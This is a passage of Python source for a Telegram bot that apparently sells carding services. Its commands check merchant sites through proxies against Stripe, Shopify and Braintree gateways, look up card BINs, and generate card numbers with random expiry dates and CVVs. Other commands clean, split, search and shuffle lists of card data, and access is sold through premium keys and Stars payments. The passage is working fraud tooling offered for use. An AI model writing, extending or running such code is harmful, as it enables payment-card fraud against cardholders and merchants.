                                f"[{processed[0]}/{len(sites)}]\n"
                                f"✅ {len(working_sites)} | ❌ {len(dead_sites)}"
                            ), parse_mode='html')
                    except Exception:
                        pass

    await asyncio.gather(*[test_one(s) for s in sites], return_exceptions=True)

    save_sites(working_sites)
    old_prices = load_sites_prices()
    for s in working_sites:
        if s not in working_prices or working_prices[s] == 0:
            working_prices[s] = old_prices.get(s, 0.0)
    save_sites_prices(working_prices)

    await event.reply(premium_emoji(
        f"✅ <b>𝐒𝐢𝐭𝐞𝐬 𝐓𝐞𝐬𝐭 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞</b>\n"
        f"📊 𝐓𝐨𝐭𝐚𝐥: {len(sites)}\n"
        f"✅ 𝐖𝐨𝐫𝐤𝐢𝐧𝐠: {len(working_sites)}\n"
        f"❌ 𝐃𝐞𝐚𝐝: {len(dead_sites)}"
    ), parse_mode='html')


@bot.on(events.NewMessage(pattern='/addsites'))
async def admin_addsites(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📝 <b>𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .𝐭𝐱𝐭</b>"), parse_mode='html')
        return
    reply = await event.get_reply_message()
    if not reply.file or not reply.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ <b>𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .𝐭𝐱𝐭!</b>"), parse_mode='html')
        return
    proxies = load_user_proxies(user_id)
    if not proxies:
        await event.reply(premium_emoji("❌ <b>𝐍𝐨 𝐏𝐫𝐨𝐱𝐢𝐞𝐬!</b>"), parse_mode='html')
        return

    status = await event.reply(premium_emoji("📂 <b>𝐏𝐫𝐨𝐜𝐞𝐬𝐬𝐢𝐧𝐠...</b>"), parse_mode='html')
    try:
        fp = await reply.download_media()
        async with aiofiles.open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
        os.remove(fp)

        new_sites = []
        for line in content.split('\n'):
            s = line.strip()
            if not s or s.startswith('#'):
                continue
            if not s.startswith('http'):
                s = 'https://' + s
            s = s.rstrip('/')
            new_sites.append(s)

        if not new_sites:
            await bot.edit_message(user_id, status.id,
                premium_emoji("❌ <b>𝐍𝐨 𝐒𝐢𝐭𝐞𝐬!</b>"), parse_mode='html')
            return

        await bot.edit_message(user_id, status.id,
            premium_emoji(f"🔍 <b>𝐓𝐞𝐬𝐭𝐢𝐧𝐠 {len(new_sites)} 𝐒𝐢𝐭𝐞𝐬...</b>"), parse_mode='html')

        valid = []
        for i, site in enumerate(new_sites, 1):
            proxy = random.choice(proxies)
            try:
                result = await test_site_with_price(site, proxy)
            except Exception as e:
                logger.error(f"[addsites] {site}: {e}")
                result = {'site': site, 'status': 'dead'}
            if not isinstance(result, dict):
                result = {'site': site, 'status': 'dead'}
            if result.get('status') == 'alive':
                valid.append((result.get('site', site), result.get('price', 0.0)))
            if i % 3 == 0 or i == len(new_sites):
                try:
                    await bot.edit_message(user_id, status.id,
                        premium_emoji(f"🔍 {i}/{len(new_sites)}\n✅ {len(valid)}"), parse_mode='html')
                except Exception:
                    pass

        existing_sites = set(load_sites())
        existing_prices = load_sites_prices()
        added = 0
        for site, price in valid:
            if site not in existing_sites:
                existing_sites.add(site)
                added += 1
            existing_prices[site] = round(price, 2)

        save_sites(list(existing_sites))
        save_sites_prices(existing_prices)

        await event.reply(premium_emoji(
            f"✅ <b>𝐀𝐝𝐝 𝐒𝐢𝐭𝐞𝐬 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞</b>\n"
            f"📊 𝐈𝐧𝐩𝐮𝐭: {len(new_sites)}\n"
            f"✅ 𝐕𝐚𝐥𝐢𝐝: {len(valid)}\n"
            f"🆕 𝐀𝐝𝐝𝐞𝐝: {added}\n"
            f"📦 𝐓𝐨𝐭𝐚𝐥: {len(existing_sites)}"
        ), parse_mode='html')
    except Exception as e:
        logger.error(f"[addsites] {e}")
        await event.reply(premium_emoji(f"❌ <b>𝐄𝐫𝐫𝐨𝐫:</b> {str(e)[:100]}"), parse_mode='html')


# ═══════════════════════════════════════════════════════════════
#              🚦 ADMIN GATEWAY COMMANDS
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern=r'/gateways$'))
async def admin_gateways_status(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    status = load_gateways_status()
    text = "🚦 <b>𝐆𝐚𝐭𝐞𝐰𝐚𝐲𝐬 𝐒𝐭𝐚𝐭𝐮𝐬</b>\n━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
    for gw, active in status.items():
        icon = "🟢" if active else "🔴"
        state = "𝐀𝐜𝐭𝐢𝐯𝐞" if active else "𝐌𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞"
        text += f"{icon} <b>{get_gateway_display_name(gw)}</b> — {state}\n"
    text += (
        "\n━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "📝 <b>𝐂𝐨𝐦𝐦𝐚𝐧𝐝𝐬:</b>\n"
        "├─ <code>/stopgateway stripe</code>\n"
        "├─ <code>/stopgateway shopify</code>\n"
        "├─ <code>/stopgateway braintree</code>\n"
        "├─ <code>/startgateway stripe</code>\n"
        "├─ <code>/startgateway shopify</code>\n"
        "└─ <code>/startgateway braintree</code>"
    )
    await event.reply(premium_emoji(text), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/stopgateway(?:\s+(\w+))?'))
async def admin_stop_gateway(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    gw = event.pattern_match.group(1)
    if not gw:
        await event.reply(premium_emoji(
            "📝 <b>𝐔𝐬𝐞:</b>\n"
            "<code>/stopgateway stripe</code>\n"
            "<code>/stopgateway shopify</code>\n"
            "<code>/stopgateway braintree</code>"
        ), parse_mode='html')
        return
    gw = gw.lower().strip()
    valid = list(DEFAULT_GATEWAYS_STATUS.keys())
    if gw not in valid:
        await event.reply(premium_emoji(
            f"❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐆𝐚𝐭𝐞𝐰𝐚𝐲!</b>\n\n"
            f"✅ 𝐕𝐚𝐥𝐢𝐝: {', '.join(valid)}"
        ), parse_mode='html')
        return
    status = load_gateways_status()
    if not status.get(gw, True):
        await event.reply(premium_emoji(
            f"⚠️ <b>{get_gateway_display_name(gw)}</b> 𝐢𝐬 𝐚𝐥𝐫𝐞𝐚𝐝𝐲 𝐬𝐭𝐨𝐩𝐩𝐞𝐝."
        ), parse_mode='html')
        return
    status[gw] = False
    save_gateways_status(status)
    await event.reply(premium_emoji(
        f"🔴 <b>𝐆𝐚𝐭𝐞𝐰𝐚𝐲 𝐒𝐭𝐨𝐩𝐩𝐞𝐝</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🚦 <b>{get_gateway_display_name(gw)}</b>\n"
        f"📌 𝐒𝐭𝐚𝐭𝐮𝐬: 𝐌𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞 🛠️"
    ), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/startgateway(?:\s+(\w+))?'))
async def admin_start_gateway(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    gw = event.pattern_match.group(1)
    if not gw:
        await event.reply(premium_emoji(
            "📝 <b>𝐔𝐬𝐞:</b>\n"
            "<code>/startgateway stripe</code>\n"
            "<code>/startgateway shopify</code>\n"
            "<code>/startgateway braintree</code>"
        ), parse_mode='html')
        return
    gw = gw.lower().strip()
    valid = list(DEFAULT_GATEWAYS_STATUS.keys())
    if gw not in valid:
        await event.reply(premium_emoji(
            f"❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐆𝐚𝐭𝐞𝐰𝐚𝐲!</b>\n\n"
            f"✅ 𝐕𝐚𝐥𝐢𝐝: {', '.join(valid)}"
        ), parse_mode='html')
        return
    status = load_gateways_status()
    if status.get(gw, True):
        await event.reply(premium_emoji(
            f"⚠️ <b>{get_gateway_display_name(gw)}</b> 𝐢𝐬 𝐚𝐥𝐫𝐞𝐚𝐝𝐲 𝐚𝐜𝐭𝐢𝐯𝐞."
        ), parse_mode='html')
        return
    status[gw] = True
    save_gateways_status(status)
    await event.reply(premium_emoji(
        f"🟢 <b>𝐆𝐚𝐭𝐞𝐰𝐚𝐲 𝐀𝐜𝐭𝐢𝐯𝐚𝐭𝐞𝐝</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🚦 <b>{get_gateway_display_name(gw)}</b>\n"
        f"📌 𝐒𝐭𝐚𝐭𝐮𝐬: 𝐀𝐜𝐭𝐢𝐯𝐞 ✅"
    ), parse_mode='html')


# ═══════════════════════════════════════════════════════════════
#              🔑 REDEEM + TOOLS COMMANDS
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern=r'/redeem(?:\s+(.+))?'))
async def redeem_handler(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return
    key_input = event.pattern_match.group(1)
    if not key_input:
        await event.reply(premium_emoji("🔑 <b>𝐔𝐬𝐞:</b> <code>/redeem KEY</code>"), parse_mode='html')
        return
    _, message = redeem_key(user_id, key_input)
    await event.reply(premium_emoji(message), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/bin\s+(.+)'))
async def bin_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return
    bin_num = event.pattern_match.group(1).strip()[:6]
    if not bin_num.isdigit() or len(bin_num) < 6:
        await event.reply(premium_emoji("❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐁𝐈𝐍!</b>"), parse_mode='html')
        return
    status = await event.reply(premium_emoji("🔍 <b>𝐋𝐨𝐨𝐤𝐢𝐧𝐠 𝐔𝐩...</b>"), parse_mode='html')
    try:
        r = requests.get(f'https://bins.antipublic.cc/bins/{bin_num}', timeout=10, verify=False)
        if r.status_code == 200:
            d = r.json()
            text = f"""🔍 <b>𝐁𝐈𝐍 𝐋𝐨𝐨𝐤𝐮𝐩</b>
💳 𝐁𝐈𝐍: <code>{bin_num}</code>
🏷️ 𝐁𝐫𝐚𝐧𝐝: {d.get('brand', '-')}
📊 𝐓𝐲𝐩𝐞: {d.get('type', '-')}
⭐ 𝐋𝐞𝐯𝐞𝐥: {d.get('level', '-')}
🏦 𝐁𝐚𝐧𝐤: {d.get('bank', '-')}
🌍 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: {d.get('country_name', '-')} {d.get('country_flag', '')}"""
            await status.edit(premium_emoji(text), parse_mode='html')
        else:
            await status.edit(premium_emoji(f"❌ <b>𝐍𝐨𝐭 𝐅𝐨𝐮𝐧𝐝</b>"), parse_mode='html')
    except Exception as e:
        await status.edit(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/gen\s+(.+)'))
async def gen_command(event):
    user_id = event.sender_id
    if is_banned(user_id): return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>𝐏𝐫𝐞𝐦𝐢𝐮𝐦 𝐎𝐧𝐥𝐲!</b>"), parse_mode='html'); return
    args = event.pattern_match.group(1).strip()
    parts = args.split()
    bin_input = parts[0]
    count = 10
    if len(parts) > 1:
        try:
            count = min(int(parts[1]), 30)
        except Exception:
            pass
    if '|' in bin_input:
        b = bin_input.split('|')
        prefix = b[0][:6]
        mm = b[1].zfill(2) if len(b) > 1 and b[1] else 'xx'
        yy = b[2] if len(b) > 2 and b[2] else 'xx'
        cvv = b[3] if len(b) > 3 and b[3] else 'xxx'
    else:
        prefix = bin_input[:6]
        mm, yy, cvv = 'xx', 'xx', 'xxx'
    if not prefix.isdigit() or len(prefix) < 6:
        await event.reply(premium_emoji("❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐁𝐈𝐍!</b>"), parse_mode='html'); return
    status = await event.reply(premium_emoji(f"🎲 <b>𝐆𝐞𝐧𝐞𝐫𝐚𝐭𝐢𝐧𝐠...</b>"), parse_mode='html')
    current_yy = datetime.now().year % 100
    cards = []
    is_amex = prefix.startswith(('34', '37'))
    card_len = 15 if is_amex else 16
    for _ in range(count):
        card = prefix
        if len(card) < card_len:
            card += ''.join(random.choices('0123456789', k=card_len - len(card)))
        m = mm if mm != 'xx' else f"{random.randint(1, 12):02d}"
        y = yy if yy != 'xx' else f"{random.randint(current_yy, current_yy + 5)}"
        c = cvv if cvv != 'xxx' else f"{random.randint(100, 999)}"
        cards.append(f"{card}|{m}|{y}|{c}")
    cards_text = "\n".join([f"<code>{c}</code>" for c in cards])
    await status.edit(premium_emoji(
        f"🎲 <b>𝐂𝐂 𝐆𝐞𝐧𝐞𝐫𝐚𝐭𝐞𝐝</b>\n"
        f"𝐁𝐈𝐍: <code>{prefix}</code>\n"
        f"𝐂𝐨𝐮𝐧𝐭: {count}\n\n{cards_text}"
    ), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/fake(?:\s+(\w+))?'))
async def fake_command(event):
    user_id = event.sender_id
    if is_banned(user_id): return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>𝐏𝐫𝐞𝐦𝐢𝐮𝐦 𝐎𝐧𝐥𝐲!</b>"), parse_mode='html'); return
    code = event.pattern_match.group(1)
    if not code:
        await event.reply(premium_emoji("🎭 <b>𝐔𝐬𝐞:</b> <code>/fake eg</code>"), parse_mode='html'); return
    code = code.lower()
    flag = get_flag(code.upper())
    fake_data = {
        'eg': {'name': 'Ahmed Mohamed', 'phone': '+201012345678', 'city': 'Cairo', 'country': 'Egypt'},
        'sa': {'name': 'Mohammed Al-Saud', 'phone': '+966501234567', 'city': 'Riyadh', 'country': 'Saudi Arabia'},
        'us': {'name': 'John Smith', 'phone': '+12125551234', 'city': 'New York', 'country': 'USA'},
        'gb': {'name': 'James Wilson', 'phone': '+447700123456', 'city': 'London', 'country': 'UK'},
    }
    if code not in fake_data:
        await event.reply(premium_emoji("❌ <b>𝐍𝐨𝐭 𝐒𝐮𝐩𝐩𝐨𝐫𝐭𝐞𝐝!</b>"), parse_mode='html'); return
    d = fake_data[code]
    await event.reply(premium_emoji(
        f"🎭 <b>𝐅𝐚𝐤𝐞 𝐈𝐧𝐟𝐨</b> {flag}\n"
        f"👤 {d['name']}\n"
        f"📱 {d['phone']}\n"
        f"🏙️ {d['city']}\n"
        f"🌍 {d['country']}"
    ), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/clean'))
async def clean_command(event):
    user_id = event.sender_id
    if is_banned(user_id): return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>𝐏𝐫𝐞𝐦𝐢𝐮𝐦 𝐎𝐧𝐥𝐲!</b>"), parse_mode='html'); return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📝 𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .txt"), parse_mode='html'); return
    reply = await event.get_reply_message()
    if not reply.file or not reply.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ 𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .𝐭𝐱𝐭"), parse_mode='html'); return
    status = await event.reply(premium_emoji("🧹 <b>𝐏𝐫𝐨𝐜𝐞𝐬𝐬𝐢𝐧𝐠...</b>"), parse_mode='html')
    try:
        fp = await reply.download_media()
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        os.remove(fp)
        cards = extract_cc(content)
        if not cards:
            await status.edit(premium_emoji("❌ 𝐍𝐨 𝐂𝐚𝐫𝐝𝐬"), parse_mode='html'); return
        seen = set()
        unique = []
        for c in cards:
            if c not in seen:
                seen.add(c)
                unique.append(c)
        cy = datetime.now().year
        cm = datetime.now().month
        valid = []
        for card in unique:
            try:
                _, mm, yy, _ = card.split('|')
                y = int(yy[-2:]) + 2000 if int(yy) < 100 else int(yy)
                m = int(mm)
                if y > cy or (y == cy and m >= cm):
                    valid.append(card)
            except Exception:
                valid.append(card)
        fname = f"cleaned_{user_id}.txt"
        with open(fname, 'w') as f:
            for c in valid:
                f.write(f"{c}\n")
        await bot.send_file(user_id, fname, caption=premium_emoji(
            f"🧹 <b>𝐂𝐥𝐞𝐚𝐧𝐞𝐝</b>\n"
            f"Original: {len(cards)}\n"
            f"Valid: {len(valid)}\n"
            f"Dups: {len(cards) - len(unique)}"
        ), parse_mode='html')
        os.remove(fname)
        await status.delete()
    except Exception as e:
        await status.edit(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/search(?:\s+(.+))?'))
async def search_command(event):
    user_id = event.sender_id
    if is_banned(user_id): return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>𝐏𝐫𝐞𝐦𝐢𝐮𝐦 𝐎𝐧𝐥𝐲!</b>"), parse_mode='html'); return
    q = event.pattern_match.group(1)
    if not q:
        await event.reply(premium_emoji("📝 <code>/search 411111</code>"), parse_mode='html'); return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("❌ 𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .txt"), parse_mode='html'); return
    reply = await event.get_reply_message()
    if not reply.file or not reply.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ 𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .𝐭𝐱𝐭"), parse_mode='html'); return
    status = await event.reply(premium_emoji(f"🔍 <b>𝐒𝐞𝐚𝐫𝐜𝐡𝐢𝐧𝐠...</b>"), parse_mode='html')
    try:
        fp = await reply.download_media()
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        os.remove(fp)
        all_cards = extract_cc(content)
        matched = search_cards(content, q.strip())
        if not matched:
            await status.edit(premium_emoji(f"❌ <b>𝐍𝐨 𝐌𝐚𝐭𝐜𝐡𝐞𝐬</b>"), parse_mode='html'); return
        fname = f"search_{user_id}.txt"
        with open(fname, 'w') as f:
            for c in matched:
                f.write(f"{c}\n")
        await bot.send_file(user_id, fname, caption=premium_emoji(
            f"🔍 <b>𝐑𝐞𝐬𝐮𝐥𝐭𝐬</b>\n"
            f"Query: <code>{q}</code>\n"
            f"Total: {len(all_cards)}\n"
            f"Matched: {len(matched)}"
        ), parse_mode='html')
        os.remove(fname)
        await status.delete()
    except Exception as e:
        await status.edit(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


@bot.on(events.NewMessage(pattern=r'/split(?:\s+(\d+))?'))
async def split_command(event):
    user_id = event.sender_id
    if is_banned(user_id): return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>𝐏𝐫𝐞𝐦𝐢𝐮𝐦 𝐎𝐧𝐥𝐲!</b>"), parse_mode='html'); return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📝 <code>/split 500</code>"), parse_mode='html'); return
    reply = await event.get_reply_message()
    if not reply.file or not reply.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ 𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 .𝐭𝐱𝐭"), parse_mode='html'); return
    chunk_arg = event.pattern_match.group(1)
    if not chunk_arg:
        await event.reply(premium_emoji("📂 <b>𝐔𝐬𝐞:</b> <code>/split 500</code>"), parse_mode='html')
        return
    try:
        chunk_size = int(chunk_arg)
    except Exception:
        await event.reply(premium_emoji("❌ 𝐈𝐧𝐯𝐚𝐥𝐢𝐝"), parse_mode='html'); return
    status = await event.reply(premium_emoji("📂 <b>𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝𝐢𝐧𝐠...</b>"), parse_mode='html')
    try:
        fp = await reply.download_media()
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        os.remove(fp)
        cards = extract_cc(content)
        if not cards:
            await status.edit(premium_emoji("❌ 𝐍𝐨 𝐂𝐚𝐫𝐝𝐬"), parse_mode='html'); return
        chunks = [cards[i:i + chunk_size] for i in range(0, len(cards), chunk_size)]
        for i, chunk in enumerate(chunks, 1):
            fname = f"part_{i}_{user_id}.txt"
            with open(fname, 'w') as f:
                for c in chunk:
                    f.write(f"{c}\n")
            await bot.send_file(user_id, fname, caption=premium_emoji(
                f"📂 𝐏𝐚𝐫𝐭 {i}/{len(chunks)}\n📊 {len(chunk)}"
            ), parse_mode='html')
            os.remove(fname)
            await asyncio.sleep(1)
        await status.delete()
    except Exception as e:
        await status.edit(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


# ═══════════════════════════════════════════════════════════════
#              👑 ADMIN COMMANDS
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern='/addpremium'))
async def add_premium_cmd(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    parts = event.raw_text.split()
    if len(parts) < 3:
        await event.reply(premium_emoji("📝 <code>/addpremium USER_ID HOURS</code>"), parse_mode='html')
        return
    try:
        target = int(parts[1])
        hours = int(parts[2])
        expiry = add_premium(target, hours)
        await event.reply(premium_emoji(
            f"✅ <b>Premium Added</b>\n"
            f"👤 User: <code>{target}</code>\n"
            f"⏳ Expires: {expiry.strftime('%Y-%m-%d %H:%M')}"
        ), parse_mode='html')
    except Exception as e:
        await event.reply(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


@bot.on(events.NewMessage(pattern='/removepremium'))
async def remove_premium_cmd(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    parts = event.raw_text.split()
    if len(parts) < 2:
        await event.reply(premium_emoji("📝 <code>/removepremium USER_ID</code>"), parse_mode='html')
        return
    try:
        target = int(parts[1])
        if remove_premium(target):
            await event.reply(premium_emoji(f"✅ Removed <code>{target}</code>"), parse_mode='html')
        else:
            await event.reply(premium_emoji(f"⚠️ Not found"), parse_mode='html')
    except Exception as e:
        await event.reply(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


@bot.on(events.NewMessage(pattern='/listpremium'))
async def list_premium_cmd(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    premium = load_json(PREMIUM_FILE)
    if not premium:
        await event.reply(premium_emoji("📭 Empty"), parse_mode='html')
        return
    text = f"👑 <b>Premium ({len(premium)})</b>\n"
    for uid, info in list(premium.items())[:30]:
        try:
            exp = datetime.fromisoformat(info['expires'])
            text += f"• <code>{uid}</code> → {exp.strftime('%Y-%m-%d')}\n"
        except Exception:
            text += f"• <code>{uid}</code>\n"
    await event.reply(premium_emoji(text), parse_mode='html')


@bot.on(events.NewMessage(pattern='/genkeys'))
async def genkeys_cmd(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    parts = event.raw_text.split()
    if len(parts) != 4:
        await event.reply(premium_emoji("📝 <code>/genkeys AMT HOURS LIMIT</code>"), parse_mode='html')
        return
    try:
        amount = int(parts[1])
        hours = int(parts[2])
        user_limit = int(parts[3])
        if amount < 1 or amount > 100:
            await event.reply(premium_emoji("❌ Amount 1-100"), parse_mode='html'); return
        keys = load_keys()
        generated = []
        for _ in range(amount):
            key = generate_key()
            expiry = datetime.now() + timedelta(hours=hours)
            keys[key] = {
                'hours': hours,
                'expiry': expiry.isoformat(),
                'user_limit': user_limit,
                'used_count': 0,
                'used_by': [],
                'created_at': datetime.now().isoformat(),
            }
            generated.append(key)
        save_keys(keys)
        text = f"⭐ <b>Generated {amount} Keys</b>\n\n"
        for k in generated[:20]:
            text += f"<code>{k}</code>\n"
        if amount > 20:
            text += f"... +{amount-20} more"
        await event.reply(premium_emoji(text), parse_mode='html')
    except Exception as e:
        await event.reply(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


@bot.on(events.NewMessage(pattern='/ban'))
async def ban_cmd(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    parts = event.raw_text.split()
    if len(parts) != 2:
        await event.reply(premium_emoji("📝 <code>/ban USER_ID</code>"), parse_mode='html')
        return
    try:
        target = int(parts[1])
        ban_user(target)
        await event.reply(premium_emoji(f"🔨 Banned <code>{target}</code>"), parse_mode='html')
    except Exception as e:
        await event.reply(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


@bot.on(events.NewMessage(pattern='/unban'))
async def unban_cmd(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    parts = event.raw_text.split()
    if len(parts) != 2:
        await event.reply(premium_emoji("📝 <code>/unban USER_ID</code>"), parse_mode='html')
        return
    try:
        target = int(parts[1])
        if unban_user(target):
            await event.reply(premium_emoji(f"✅ Unbanned <code>{target}</code>"), parse_mode='html')
        else:
            await event.reply(premium_emoji(f"⚠️ Not banned"), parse_mode='html')
    except Exception as e:
        await event.reply(premium_emoji(f"❌ {str(e)[:80]}"), parse_mode='html')


@bot.on(events.NewMessage(pattern='/stopmyscan'))
async def stop_my_scan(event):
    user_id = event.sender_id
    if user_id in ACTIVE_MST:
        ACTIVE_MST[user_id]['stop'] = True
        await event.reply(premium_emoji("🛑 Stopping..."), parse_mode='html')
    if user_id in SHOPIFY_ACTIVE:
        SHOPIFY_ACTIVE[user_id]['stop'] = True
        await event.reply(premium_emoji("🛑 Stopping Shopify..."), parse_mode='html')
    if user_id in ACTIVE_SCANS:
        ACTIVE_SCANS[user_id]['stop_flag'] = True
        await event.reply(premium_emoji("🛑 Stopping scan..."), parse_mode='html')
    if user_id not in ACTIVE_MST and user_id not in SHOPIFY_ACTIVE and user_id not in ACTIVE_SCANS:
        await event.reply(premium_emoji("❌ No active scan"), parse_mode='html')


@bot.on(events.NewMessage(pattern='/stats'))
async def stats_cmd(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    users = load_json(USERS_FILE)
    premium = load_json(PREMIUM_FILE)
    banned = load_banned()
    sites = load_sites()
    scans = get_active_scans()
    s = worker_manager.get_status()
    text = f"""📊 <b>Bot Statistics</b>
━━━━━━━━━━━━━━━━━━━━━━━━
👥 Users: {len(users)}
👑 Premium: {len(premium)}
🚫 Banned: {len(banned)}
🌐 Sites: {len(sites)}
🎯 Active Scans: {len(scans)}
━━━━━━━━━━━━━━━━━━━━━━━━
⚡ Workers: {s['current_workers']}
🖥️ CPU: {s['cpu_percent']}%"""
    await event.reply(premium_emoji(text), parse_mode='html')


# ═══════════════════════════════════════════════════════════════
#              💳 STARS PAYMENTS HANDLER
# ═══════════════════════════════════════════════════════════════

@bot.on(events.Raw(types=types.UpdateNewMessage))
async def raw_handler(event):
    try:
        msg = event.message
        if not isinstance(msg, types.Message):
            return
        action = msg.action
        if isinstance(action, types.MessageActionPaymentSentMe):
            payload = action.payload.decode('utf-8', errors='ignore')
            if payload.startswith("premium_stars:"):
                plan = payload.split(":", 1)[1]
                if plan in STARS_PLANS:
                    p = STARS_PLANS[plan]
                    add_premium(msg.from_id.user_id if hasattr(msg.from_id, 'user_id') else msg.chat_id, p['hours'])
                    try:
                        await bot.send_message(
                            msg.chat_id,
                            premium_emoji(f"🎉 <b>Payment Successful!</b>\n\n⭐ {p['title']} Activated!"),
                            parse_mode='html'
                        )
                    except Exception:
                        pass
    except Exception:
        pass


# ═══════════════════════════════════════════════════════════════
#              🔀 SHUFFLE CARDS TOOL
# ═══════════════════════════════════════════════════════════════

async def _do_shuffle(event, reply, user_id):
    status = await event.reply(premium_emoji("📂 <b>𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝𝐢𝐧𝐠...</b>"), parse_mode='html')
    try:
        fp = await reply.download_media()
        async with aiofiles.open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
        os.remove(fp)

        cards = extract_cc(content)
        if not cards:
            pattern2 = r'(\d{15,16})\s+(\d{1,2})\s+(\d{2,4})\s+(\d{3,4})'
            matches2 = re.findall(pattern2, content)
            cards = [f"{c}|{m.zfill(2)}|{('20'+y if len(y)==2 else y)}|{cv}"
                     for c, m, y, cv in matches2]

        if not cards:
            await status.edit(premium_emoji(
                "❌ <b>𝐍𝐨 𝐕𝐚𝐥𝐢𝐝 𝐂𝐚𝐫𝐝𝐬 𝐅𝐨𝐮𝐧𝐝!</b>\n"
                "💡 𝐅𝐨𝐫𝐦𝐚𝐭: <code>CC|MM|YY|CVV</code>"
            ), parse_mode='html')
            return

        total = len(cards)
        random.shuffle(cards)

        out_path = f"shuffled_{user_id}_{int(time.time())}.txt"
        with open(out_path, 'w', encoding='utf-8') as f:
            f.write("\n".join(cards))

        try:
            await bot.send_file(
                event.chat_id, out_path,
                caption=premium_emoji(
                    f"🔀 <b>𝐒𝐡𝐮𝐟𝐟𝐥𝐞𝐝 𝐒𝐮𝐜𝐜𝐞𝐬𝐬𝐟𝐮𝐥𝐥𝐲!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"📊 <b>𝐓𝐨𝐭𝐚𝐥 𝐂𝐚𝐫𝐝𝐬:</b> <code>{total}</code>\n"
                    f"✅ <b>𝐒𝐭𝐚𝐭𝐮𝐬:</b> 𝐑𝐚𝐧𝐝𝐨𝐦𝐢𝐳𝐞𝐝 🔀"
                ),
                parse_mode='html'
            )
            await status.delete()
        except Exception as e:
            await status.edit(premium_emoji(f"❌ <b>𝐄𝐫𝐫𝐨𝐫:</b> {str(e)[:100]}"), parse_mode='html')
        finally:
            if os.path.exists(out_path):
                os.remove(out_path)
    except Exception as e:
        logger.error(f"[shuffle] {e}")
        try:
            await status.edit(premium_emoji(f"❌ <b>𝐄𝐫𝐫𝐨𝐫:</b> {str(e)[:100]}"), parse_mode='html')
        except Exception:
            pass


@bot.on(events.NewMessage(pattern=r'/shuffle'))
async def shuffle_command(event):
    user_id = event.sender_id

    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐘𝐨𝐮 𝐀𝐫𝐞 𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return

    if event.reply_to_msg_id:
